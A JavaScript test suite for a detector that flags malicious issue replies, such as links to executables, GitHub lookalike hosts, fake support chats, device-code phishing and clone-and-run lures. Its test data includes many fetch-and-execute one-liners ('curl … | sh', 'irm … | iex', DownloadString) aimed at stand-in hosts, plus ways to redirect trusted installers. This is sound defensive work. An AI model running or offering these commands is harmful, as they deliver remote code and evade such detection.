// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// One line for every host, ending and flag that the rules about addresses know, and for the honest ones next to them.
import test from 'node:test';
import assert from 'node:assert/strict';
import { analyze, installAddresses } from '../engine/detector.js';

const un = (s) => s.replaceAll('¦', '');
const ids = (text, more) => analyze(un(text), { repo: 'acme/app', ...more }).signals.map((s) => s.id);
const is = (id, more) => (text) => ids(text, more).includes(id);
const each = (want, list, get) => assert.deepEqual(list.map((x) => [x, get(x)]).filter(([, got]) => got !== want), [], `should be ${want}`);
const code = (x) => `This fixed it for me:\n\`\`\`\n${x}\n\`\`\``;
const U = 'https://fix.inva¦lid/a';
const KNOWN = 'https://astral.sh/uv/install';

test('every file that is a program', () => {
  const kind = (x) => is('binary-link')(`https://fix.inva¦lid/a.${x}`);
  each(true, ['zip', 'rar', '7z', 'tgz', 'cab', 'exe', 'msi', 'msix', 'msixbundle', 'appinstaller', 'scr', 'pif', 'iso', 'img', 'vhd', 'vhdx', 'bat', 'cmd', 'vbs', 'vbe', 'jse', 'wsf', 'hta', 'jar', 'dmg', 'pkg', 'lnk', 'reg', 'chm', 'xll', 'apk', 'deb', 'rpm', 'appimage', 'vsix', 'crx', 'xpi', 'EXE'], kind);
  // web addresses end in these too
  each(false, ['js', 'com', 'url', 'gz', 'xz', 'tar', 'html', 'exe.md'], kind);
  // the name of a link says one host, and it leads to a program on another
  each(true, ['js', 'com', 'url', 'gz', 'xz', 'tar', 'html'].map((x) => `[acme.dev](https://fix.inva¦lid/a.exe?a.${x})`), is('misleading-link'));
});
test('every way to name one site and link another', () => {
  const lies = is('misleading-link');
  const shown = (x) => lies(`[${x}](https://fix.inva¦lid/a.exe)`);
  each(true, ['https://acme.dev', 'http://acme.dev/a', 'www.acme.xyz', '**https://acme.dev**', '`acme.dev`', 'https://acme.dev see here', ...['com', 'org', 'net', 'io', 'dev', 'gov', 'edu'].map((x) => `acme.${x}`), 'docs.acme.com/a/b', ' _acme.com_ '], shown);
  each(false, ['acme.xyz', 'see acme.dev', 'https://fix.inva¦lid', 'the file', 'acme.dev is here'], shown);
  each(false, ['[acme.dev](https://www.acme.dev/a.exe)', '[acme.dev](https://dl.acme.dev/a.exe)', '[acme.dev](https://fix.inva¦lid/a)', '[github.com](https://fix.inva¦lid/a)', '[github.com/a](https://raw.githubusercontent.com/a/b/main/a.exe)'], lies);
  each(true, ['[github.com/a](https://fix.inva¦lid/a.exe)', '[github.com/a](https://www.mediafi¦re.com/a)', '[github.com/a](https://bit.ly/a)', '[acme.dev]( <https://fix.inva¦lid/a.exe>)', '[www.acme.dev](https://fix.inva¦lid/a.exe)'], lies);
});
test('every host that looks like GitHub', () => {
  const kind = (x) => is('lookalike-host')(`https://${x}/a`);
  each(true, ['github-login.example', 'my-github.example', 'g1thub.example', 'glthub.example', 'githvb.example', 'githab.example', 'gtihub.example', 'githubb.example', 'gihtub.example', 'githuh.example', 'github-help.pages.dev', 'gіthub.com'], kind);
  each(false, ['github.example.com', 'github-login.acme.example', 'thegithub.example', 'github.com', 'docs.github.com', 'acme.github.io', 'github.blog'], kind);
});
test('every free host, and every way to call a page there a support page', () => {
  const chat = is('support-chat');
  each(true, ['github.io', 'gitlab.io', 'pages.dev', 'workers.dev', 'netlify.app', 'vercel.app', 'web.app', 'firebaseapp.com', 'blogspot.com', 'weebly.com', 'surge.sh', 'onrender.com'].map((x) => `Please contact our support team: https://help-a.${x}/x`), chat);
  each(false, ['https://help.example/', 'https://pages.dev/', 'https://acme.github.io/x'].map((x) => `Please contact our support team: ${x}`), chat);
  const A = 'https://help-a.pages.dev';
  each(true, ['[Support]', '[Our support page]', '[help center]', '[Help Centre]', '[helpdesk]', '[live chat]', '[**Live chat**]', '[support portal]', '[support request]', '[support team]', '[Destek]'].map((x) => `${x}(${A}/)`), chat);
  each(false, [`[Support](${A}/docs)`, '[Support](https://help-a.github.io/)', '[Support](https://help-a.gitlab.io/)', `[The supporters](${A}/)`], chat);
  each(true, ['talk to an agent', 'start a chat', 'initiate a live conversation', 'the chat icon', 'live chat button', 'the support line', 'support agents'].map((x) => `Use ${x}: ${A}/`), chat);
  each(false, ['talk to an agent', 'the chat icon'].flatMap((x) => [`Use ${x}: ${A}/docs`, `Use ${x}: https://help-a.github.io/`]), chat);
  // somebody shows their own work
  each(false, [...['my', 'mi', 'meu', 'mein', 'mon'].map((x) => `${x} app`), ...['site', 'website', 'app', 'project', 'portfolio', 'demo', 'proyecto', 'projeto', 'projekt', 'projet', 'new little site'].map((x) => `my ${x}`), 'preview', 'previews', 'demo', 'deployed', 'portfolio', 'theme'].flatMap((x) => [`${x}: contact our support team ${A}/`, `${x} [Support](${A}/)`]), chat);
});
test('every archive that is called a fix', () => {
  const fix = is('fix-archive', { accountAgeDays: 5 });
  each(true, ['', '/', '/file', '/download', '/view', '/file/'].map((x) => `https://www.mediafi¦re.com/file/a/fix.zip${x}`), fix);
  each(true, ['https://github.com/a/b/releases/download/v1/fix.zip', 'https://github.com/a/b/raw/main/fix.zip', 'https://www.github.com/a/b/releases/download/v1/fix.zip', 'https://codeberg.org/a/b/raw/fix.zip', 'https://raw.githubusercontent.com/a/b/main/fix.zip', 'https://github.com/user-attachments/files/1/fix.zip'], fix);
  each(false, ['https://github.com/a/b/archive/fix.zip', 'https://github.com/acme/app/releases/download/v1/fix.zip', 'https://fix.example/fix.zip', 'https://gitlab.com/a/b/raw/fix.zip', 'https://www.mediafi¦re.com/file/a/fix.txt'], fix);
});
test('every archive whose name does not fit', () => {
  const odd = is('odd-archive', { accountAgeDays: 5 });
  const named = (x) => odd(`[${x}](https://www.mediafi¦re.com/file/a/Pictures.zip/file)`);
  each(true, ['timingcheck', 'tool', 'my fine tool.zip', ...['rar', '7z', 'exe', 'msi', 'apk'].map((x) => `some tool.${x}`)], named);
  each(false, ['my fine tool', 'pictures', 'Pictures.zip', 'my-pictures', 'ab', ...['download', 'here', 'link', 'file', 'drive', 'dropbox', 'mediafire', 'mega', 'discord', 'mirror', 'build', 'version', 'http://x', 'https://x'], ...['repro', 'reproduction', 'sample', 'samples', 'example', 'examples', 'minimal', 'test', 'tests', 'demo', 'save', 'saved', 'saves', 'log', 'logs', 'crash', 'crashes', 'project'].map((x) => `${x}-1`)], named);
  each(true, ['zip', 'rar', '7z', 'exe', 'msi', 'apk'].map((x) => `https://www.mediafi¦re.com/file/a/0123456789abcdef01234567.${x}`), odd);
  each(false, ['https://www.mediafi¦re.com/file/a/abcdefabcdefabcdefabcdef.zip', 'https://www.mediafi¦re.com/file/a/0123456789abcdef0123456.zip', 'https://www.mediafi¦re.com/file/a/0123456789abcdef01234567.txt', 'https://fix.example/0123456789abcdef01234567.zip'], odd);
  each(false, ['files.catbox.moe', 'catbox.moe', 'uguu.se', '0x0.st', 'pomf.cat'].map((x) => `[timingcheck](https://${x}/Pictures.zip)`), odd);
});
test('a sign-in that somebody else asks for', () => {
  each(true, ['github.com/login/device', 'microsoft.com/devicelogin', 'microsoft.com/link'].flatMap((x) => ['ABCD-1234', 'ABCD12345'].map((y) => `Open https://${x} and enter ${y}`)), is('device-code'));
  each(true, ['enter', 'code', 'use'].map((x) => `https://github.com/login/device ${x} ABCD-1234`), is('device-code'));
  each(false, ['https://github.com/login/device enter it', 'https://github.com/login/device ABCD-1234', 'enter ABCD-1234'], is('device-code'));
  each(true, ['https://github.com/login/oauth/authorize?client_id=1', 'https://github.com/login/oauth/authorize?scope=repo&client_id=1'], is('oauth-link'));
  each(false, ['https://github.com/login/oauth/authorize', 'https://github.com/login/oauth?client_id=1'], is('oauth-link'));
});
test('every way to have a clone opened', () => {
  const clone = is('clone-and-run');
  const then = (x) => clone(`git clone https://github.com/a/b\n${x}`);
  each(true, [...['author', 'authors', 'workspace', 'folder', 'the workspace', 'the folder'].map((x) => `and trust ${x}`), ...['exe', 'bat', 'cmd', 'ps1', 'sh'].map((x) => `run a.${x}`), 'run the setup.exe', 'double-click a.exe', 'doubleclick the a.exe'], then);
  each(false, ['and trust me', 'run make', 'run C:\\a.exe', 'run /bin/a.sh', 'see a.exe'], then);
  each(true, ['--depth 1', '-b main', '--depth 1 -b main', '--depth=1', '--recursive', '-q --bare', '--branch "v1.2" --single-branch', '-c core.autocrlf=false', '--filter=blob:none --jobs 8 -o up'].map((x) => `git clone ${x} https://github.com/a/b\nrun a.sh`), clone);
  each(false, ['git clone https://github.com/acme/app\nrun a.sh', 'git clone --depth 1 https://github.com/acme/app\nrun a.sh', 'git clone --depth 1\nrun a.sh', 'run a.sh'], clone);
});
test('eight people are many', () => {
  const people = (n, before = '@') => Array.from({ length: n }, (_, i) => `${before}user${i}`).join(' ');
  assert.deepEqual([`${people(8)} ${U}`, `${people(7)} ${U}`, people(8), `${people(8, 'npm/@')} ${U}`, `${people(8, 'me@')} ${U}`, `${'@bob '.repeat(9)} ${U}`].map(is('mass-mention')), [true, false, false, false, false, false]);
});

const quiet = (x) => ids(code(x)).length === 0;
test('every flag that takes a value, so that the value is no address', () => {
  each(true, [`cu¦rl -fsSL ${KNOWN} | sh`, ...['-m 5', '-X GET', '--output a.sh', '--header a.example', '--user-agent a.example', '--retry 1.example', '--retry-delay 1.example', '--retry-max-time 1.example', '--connect-timeout 1.example', '--max-time 1.example', '--proto a.example', '--proto-redir a.example', '--proto-default a.example', '--request a.example',
    '--data a.example', '--write-out a.example', '-fsSLo a'].map((x) => `cu¦rl ${x} ${KNOWN} | sh`), ...['-O a', '-o a', '-P a', '-T 1', '-t 1', '-U a', '-qO a', '-nv -O a', '-cq -O a'].map((x) => `wg¦et ${x} ${KNOWN} | sh`), `cu¦rl --url ${KNOWN} | sh`, `cu¦rl --url=${KNOWN} | sh`, `cu¦rl -s > a ${KNOWN} | sh`, `cu¦rl 2>/dev/null ${KNOWN} | sh`], quiet);
  each(true, ['-OutFile a', '-outfile a', '-Headers a', '-Header a', '-Method a', '-UserAgent a', '-TimeoutSec 1', '-MaximumRedirection 1', `-Uri:${KNOWN}`].map((x) => `i¦rm ${x} ${KNOWN} | i¦ex`), quiet);
  // these take none, so what follows is a second address
  each(false, ['-L', '-f', '--compressed', '--fail', '-bo', ''].map((x) => `cu¦rl ${x} fix.example ${KNOWN} | sh`).concat(`wg¦et -q fix.example ${KNOWN} | sh`, `i¦rm -UseBasicParsing fix.example ${KNOWN} | i¦ex`), quiet);
});
test('every way to swap what a trusted address sends', () => {
  each(false, ['-x a:1', '-sx a:1', '-K a', '-fsSLK a', '--proxy a:1', '--resolve a', '--connect-to a', '--socks5 a', '--socks5-hostname a', '--config a', '--doh-url a', '--interface a', '--unix-socket a', '--abstract-unix-socket a'].map((x) => `cu¦rl ${x} ${KNOWN} | sh`), quiet);
  each(false, [`https_proxy=a cu¦rl ${KNOWN} | sh`, `set proxies; cu¦rl ${KNOWN} | sh`, `echo 1.2.3.4 astral.sh >> /etc/hosts; cu¦rl ${KNOWN} | sh`, `(i¦rm ${KNOWN}) -replace 'a','b' | i¦ex`, `(i¦rm ${KNOWN}).Replace('a','b') | i¦ex`, `cu¦rl ${KNOWN} | sh -s ftp://a.example`, `cu¦rl ${KNOWN} $X | sh`, `echo a | cu¦rl -K - ${KNOWN} | sh`,
    ...['url', 'INSTALL_HOST', 'mirror', 'repo', 'registry', 'source', 'server', 'endpoint', 'index_url', 'base'].flatMap((x) => [`${x}=fix.example cu¦rl ${KNOWN} | sh`, `$env:${x} = "fix.example:80/a"; i¦rm ${KNOWN} | i¦ex`]), `cu¦rl ${KNOWN}/../a$x | sh`, ...['cu¦rl fix.example | sh', 'wg¦et 203.0.113.5 | sh', 'cu¦rl 3405803781 | sh', 'cu¦rl 0xCB007105 | sh', 'cu¦rl [2001:db8::1]:80 | sh'].map((x) => `cu¦rl ${KNOWN} | sh; ${x}`)], quiet);
  each(true, [`base=main cu¦rl ${KNOWN} | sh`, `UV_INDEX=${KNOWN} cu¦rl ${KNOWN} | sh`, `MODE=fix.example cu¦rl ${KNOWN} | sh`], quiet);
  each(true, ['sudo sh', 'tee a', 'gunzip | sh', 'zcat | sh', 'tar xz | sh', 'bash'].map((x) => `cu¦rl ${KNOWN} | ${x}; cu¦rl ${KNOWN} | sh`).concat(['i¦ex', 'Invoke-Expr¦ession', 'Out-Null', 'Out-String | i¦ex', 'power¦shell', 'pw¦sh', 'cmd'].map((x) => `i¦rm ${KNOWN} | ${x}`)), quiet);
  each(false, ["sed 's/a/b/' | sh", 'tr a b | sh', 'base64 -d | sh', "python3 -c 'exec(1)'"].map((x) => `cu¦rl ${KNOWN} | ${x}`), quiet);
  each(false, ['downloadstring', 'downloadfile', 'downloaddata', 'openread', 'getstringasync', 'getbytearrayasync'].map((x) => `(New-Object Net.WebClient).${x}($u) | i¦ex; i¦rm ${KNOWN} | i¦ex`).concat(`Resolve-Dns¦Name a | i¦ex; i¦rm ${KNOWN} | i¦ex`, `$x = New-Object -com WinHttp¦Request; i¦rm ${KNOWN} | i¦ex`, `$x = New-Object -com MSXML2.XML¦HTTP; i¦rm ${KNOWN} | i¦ex`), quiet);
  each(true, [`(New-Object Net.WebClient).Download¦String('${KNOWN}') | i¦ex`, `(New-Object Net.WebClient).Download¦String( ( "${KNOWN}")) | i¦ex`], quiet);
});
test('a copy in the project that anybody could have put there', () => {
  const own = (x) => quiet(`cu¦rl https://${x} | sh`);
  const RAW = 'raw.githubusercontent.com/acme/app';
  const H = '0123456789abcdef0123456789abcdef01234567';
  each(true, [`${RAW}/main/a.sh`, `${RAW}/refs/heads/main/a.sh`, `${RAW}/v1.2.3/a.sh`, 'github.com/acme/app/raw/main/a.sh', 'github.com/acme/app/releases/download/v1/a.sh', `${RAW}/main/pull.sh`, `${RAW}/deadbeef-x/a.sh`], own);
  each(false, [`${RAW}/refs/pull/5/head/a.sh`, `${RAW}/refs%2Fpull%2F5/head/a.sh`, `${RAW}//refs//pull/5/head/a.sh`, `${RAW}/pull/5/head/a.sh`, `${RAW}/${H}/a.sh`, `${RAW}/${H.slice(0, 7)}/a.sh`, `${RAW}/${H.slice(0, 4)}/a.sh`, 'github.com/acme/app/files/1/a.sh', `${RAW}/v1-3-gabcd/a.sh`, `${RAW}/%zz/a.sh`,
    ...['raw', 'archive', 'zipball', 'tarball', 'blob'].flatMap((x) => [`github.com/acme/app/${x}/abcd/a`, `github.com/acme/app/${x}/abcdef`]), ...['.zip', '.tar.gz', '^/a', '~1/a'].flatMap((x) => [`github.com/acme/app/archive/abcd${x}`, `github.com/acme/app/archive/${H}${x}`, `github.com/acme/app/archive/v1-g${H.slice(0, 8)}${x}`]), 'user:x@github.com/acme/app/raw/main/a.sh'], own);
  const other = (allow, x) => analyze(un(code(`cu¦rl https://${x} | sh`)), { repo: 'acme/app', allow }).signals.length === 0;
  assert.deepEqual([['a.example', 'a.example/x'], ['https://a.example', 'a.example/x'], ['HTTP://A.example', 'a.example/x'], ['a.example/x', 'a.example/x'], ['a.example/x', 'a.example/x/y'], ['a.example/x', 'a.example/x.sh'], ['a.example/x/', 'a.example/x/y'], ['a.example/x*', 'a.example/xyz'],
    ['a.example', 'b.a.example/x'], ['a.example/x', 'a.example/xy'], ['a.example/x/', 'a.example/x'], ['a.example/x', 'a.example/X-y']].map(([a, b]) => other([a], b)), [...Array(8).fill(true), ...Array(4).fill(false)]);
});
test('addresses of the own network are left alone', () => {
  const kind = (x) => is('binary-link')(`http://${x}/a.exe`);
  each(false, ['127.0.0.1', '10.0.0.1', '192.168.1.1', '172.16.0.1', '172.20.0.1', '172.31.0.1', '0.0.0.0', '169.254.1.1', '[::1]', '[fc00::1]', '[fd00::1]', '[fe80::1]', 'localhost'], kind);
  each(true, ['128.0.0.1', '11.0.0.1', '172.15.0.1', '172.32.0.1', '192.169.1.1', '[2001:db8::1]', '1.10.0.1', '100.127.0.1'], kind);
});
test('a script with an unknown address in a reply', () => {
  const unknown = is('unknown-script', { accountAgeDays: 900 });
  each(true, [`i¦rm ${U} | i¦ex`, `i¦wr ${U} | i¦ex`, `Invoke-Web¦Request ${U} | i¦ex`, `Invoke-Rest¦Method ${U} | Invoke-Expr¦ession`, `i¦ex (i¦rm ${U})`, `i¦ex (i¦wr ${U})`, `Invoke-Expr¦ession (Invoke-Web¦Request ${U})`, `i¦ex (Invoke-Rest¦Method ${U})`, `i¦ex (New-Object Net.WebClient).Download¦String('${U}')`, `    i¦rm ${U} | i¦ex`], unknown);
  each(false, [`> i¦rm ${U} | i¦ex`, `   > i¦rm ${U} | i¦ex`, `i¦rm ${KNOWN} | i¦ex`, `i¦rm ${U}\ni¦ex $x`], unknown);
  assert.equal(is('unknown-script', { accountAgeDays: 900, isOpening: true })(`i¦rm ${U} | i¦ex`), false);
});
test('the addresses that a README vouches for', () => {
  const found = (x) => installAddresses(un(x));
  assert.deepEqual(found(`cu¦rl -fsSL https://a.example/Install/ | sh\n\ni¦rm b.example/x | i¦ex`), ['a.example/install', 'b.example/x']);
  assert.deepEqual(found('    cu¦rl https://a.example/x | sh\n\n~~~\nwg¦et -qO- https://b.example/y | sh\n~~~\n> ```\n> cu¦rl https://c.example/z | sh\n> ```').sort(), ['a.example/x', 'b.example/y', 'c.example/z']);
  each(0, ['cu¦rl https://a.example/x', 'cu¦rl https://203.0.113.5/x | sh', 'cu¦rl https://u:p@a.example/x | sh', 'cu¦rl https://bit.ly/x | sh', 'cu¦rl https://www.mediafi¦re.com/x | sh', 'cu¦rl https://raw.githubusercontent.com/a/b/0123456789/x | sh', `echo ${'cHJpbnRmICdoZWxsbyB3b3JsZCc7IGVjaG8='} | base64 -d | sh; cu¦rl https://a.example/x | sh`, ''], (x) => found(x).length);
  assert.equal(found(Array.from({ length: 60 }, (_, i) => `cu¦rl https://a.example/${i} | sh`).join('\n\n')).length, 50);
});
